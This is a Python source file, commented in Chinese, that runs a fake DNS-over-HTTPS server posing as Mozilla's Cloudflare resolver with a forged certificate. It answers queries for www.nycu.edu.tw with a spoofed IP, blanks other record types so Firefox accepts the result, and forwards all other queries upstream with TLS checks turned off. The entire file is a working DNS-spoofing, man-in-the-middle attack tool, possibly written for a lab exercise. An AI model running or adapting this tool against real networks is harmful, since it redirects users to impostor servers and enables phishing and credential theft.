import asyncio
import base64
import logging
import socket
import struct
import os
import httpx
from quart import Quart, request, Response
from hypercorn.config import Config
from hypercorn.asyncio import serve

# ── 設定區 ────────────────────────────────────────────────────────────
# 這些 IP 與域名應根據你的環境進行調整
SPOOF_IP = "10.0.2.15"           # 偽造網頁伺服器的 IP (Web Server B)
TARGET_DOMAIN = "www.nycu.edu.tw" # 攻擊目標域名
REAL_DOH_URL = "https://mozilla.cloudflare-dns.com/dns-query"

# 憑證路徑 (必須包含 CN=mozilla.cloudflare-dns.com)
CERT_FILE = "certificates/cloudflare.crt"
KEY_FILE  = "certificates/cloudflare.key"

app = Quart(__name__)
logging.basicConfig(level=logging.INFO, format="[DoH] %(message)s")
log = logging.getLogger(__name__)

# ── DNS 輔助函式 ───────────────────────────────────────────────────────

def _read_name(data: bytes, offset: int) -> tuple[str, int]:
    """解析 DNS 封包中的域名格式[cite: 4]"""
    labels = []
    while True:
        length = data[offset]
        if length == 0:
            offset += 1
            break
        if (length & 0xC0) == 0xC0:  # 處理指標壓縮
            ptr = struct.unpack("!H", data[offset:offset+2])[0] & 0x3FFF
            sub_name, _ = _read_name(data, ptr)
            labels.append(sub_name)
            offset += 2
            break
        else:
            offset += 1
            labels.append(data[offset:offset+length].decode("ascii", errors="replace"))
            offset += length
    return ".".join(labels), offset

def parse_dns_query(data: bytes) -> tuple[str, int] | None:
    """從 DNS 封包提取域名與查詢類型 (QTYPE)"""
    try:
        if len(data) < 12: return None
        qname, offset = _read_name(data, 12)
        qtype = struct.unpack("!H", data[offset:offset+2])[0]
        return qname.lower(), qtype
    except Exception:
        return None

def build_empty_response(query: bytes) -> bytes:
    """針對非 A 紀錄查詢 (如 AAAA) 回傳正確的空回應，避免 Firefox 卡住[cite: 3]"""
    if len(query) < 12: return b""
    # Header: QR=1, AA=1, RA=1, Answers=0[cite: 3]
    header = query[:2] + b"\x81\x80" + query[4:6] + b"\x00\x00\x00\x00\x00\x00"
    _, offset = _read_name(query, 12)
    question = query[12:offset+4] # 包含原始的 Question 區段
    return header + question

def build_spoofed_response(query: bytes, ip: str) -> bytes:
    """構造偽造的 A 紀錄回應[cite: 4]"""
    if len(query) < 12: return b""
    tx_id = query[:2]
    header = tx_id + b"\x81\x80" + query[4:6] + b"\x00\x01\x00\x00\x00\x00"
    
    _, offset = _read_name(query, 12)
    question = query[12:offset+4]

    # Answer: Pointer(0xc00c), Type A, Class IN, TTL 300, Len 4, IP[cite: 4]
    answer = b"\xc0\x0c" + b"\x00\x01\x00\x01" + b"\x00\x00\x01\x2c" + \
             b"\x00\x04" + socket.inet_aton(ip)
    return header + question + answer

# ── Quart 路由 ─────────────────────────────────────────────────────────

@app.route('/dns-query', methods=['GET', 'POST'])
async def doh_handler():
    dns_payload = None

    if request.method == 'GET':
        dns_b64 = request.args.get('dns', '')
        # 補齊 Base64 padding[cite: 2]
        dns_b64 += '=' * (-len(dns_b64) % 4) 
        try:
            dns_payload = base64.urlsafe_b64decode(dns_b64)
        except Exception:
            return "Invalid Base64", 400
    else:
        dns_payload = await request.get_data()

    if not dns_payload:
        return "Bad Request", 400

    parsed = parse_dns_query(dns_payload)
    if parsed:
        qname, qtype = parsed
        # 轉為小寫比對，避免大小寫不一導致比對失敗[cite: 2]
        if qname.rstrip('.') == TARGET_DOMAIN.lower(): 
            if qtype == 1:  # A Record[cite: 2]
                log.info(f"SPOOFING A RECORD: {qname} -> {SPOOF_IP}")
                reply = build_spoofed_response(dns_payload, SPOOF_IP)
            else:           # AAAA, HTTPS, etc.[cite: 2]
                log.info(f"RETURNING EMPTY: {qname} (type {qtype})")
                reply = build_empty_response(dns_payload)
            
            # 強制指定 Content-Length 幫助 Firefox 穩定接收封包
            headers = {
                'Content-Type': 'application/dns-message',
                'Content-Length': str(len(reply))
            }
            return Response(reply, headers=headers)

    # 轉發邏輯保持不變
    log.info(f"FORWARDING: {parsed[0] if parsed else 'Unknown'}")
    async with httpx.AsyncClient(http2=True, verify=False) as client:
        try:
            resp = await client.post(REAL_DOH_URL, content=dns_payload, 
                                     headers={'content-type': 'application/dns-message'})
            return Response(resp.content, mimetype='application/dns-message')
        except Exception as e:
            log.error(f"Forward error: {e}")
            return "Upstream error", 502

# ── 主程式 ──

async def run():
    config = Config()
    config.bind = ["0.0.0.0:4443"]
    config.certfile = CERT_FILE
    config.keyfile  = KEY_FILE
    config.alpn_protocols = ["h2", "http/1.1"] # 關鍵：宣告支援 HTTP/2[cite: 4]
    config.keep_alive_timeout = 5 # 保持連線，避免 Firefox 頻繁重連導致 handshake 錯誤
    
    log.info(f"Fake DoH Server running on :{config.bind[0]}")
    log.info(f"Targeting: {TARGET_DOMAIN} -> {SPOOF_IP}")

    await serve(app, config)

if __name__ == "__main__":
    asyncio.run(run())
